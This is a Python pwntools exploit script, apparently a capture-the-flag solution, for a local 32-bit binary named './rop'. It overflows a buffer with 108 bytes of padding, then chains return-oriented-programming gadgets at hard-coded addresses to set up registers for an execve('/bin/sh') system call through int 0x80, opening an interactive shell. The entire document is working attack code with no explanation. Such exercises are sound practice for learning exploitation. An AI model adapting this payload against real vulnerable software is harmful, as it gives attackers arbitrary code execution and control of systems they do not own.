#!/usr/bin/env python3
from pwn import *

context.binary = "./rop"
context.log_level = "info"

offset     = 108
pop_eax    = 0x080b454a        # pop eax ; ret
pop_ecx    = 0x0805e94f        # pop ecx ; add al, 0xf6 ; ret
pop_edx    = 0x08060b41        # pop edx ; ret
pop_ebx4   = 0x0804993a        # pop ebx ; pop esi ; pop edi ; pop ebp ; ret
int_0x80   = 0x0804b021
binsh      = 0x080b9008        # "/bin/sh" 字符串地址

io = process("./rop")
io.recvuntil(b"What do you plan to do?\n")

# execve("/bin/sh", NULL, NULL)
payload  = b"A" * offset
payload += p32(pop_ecx)  + p32(0)                        # ecx = 0
payload += p32(pop_eax)  + p32(0xb)                      # eax = 11 (execve)
payload += p32(pop_edx)  + p32(0)                        # edx = 0
payload += p32(pop_ebx4) + p32(binsh) + p32(0)*3         # ebx = "/bin/sh"
payload += p32(int_0x80)

io.sendline(payload)
io.interactive()
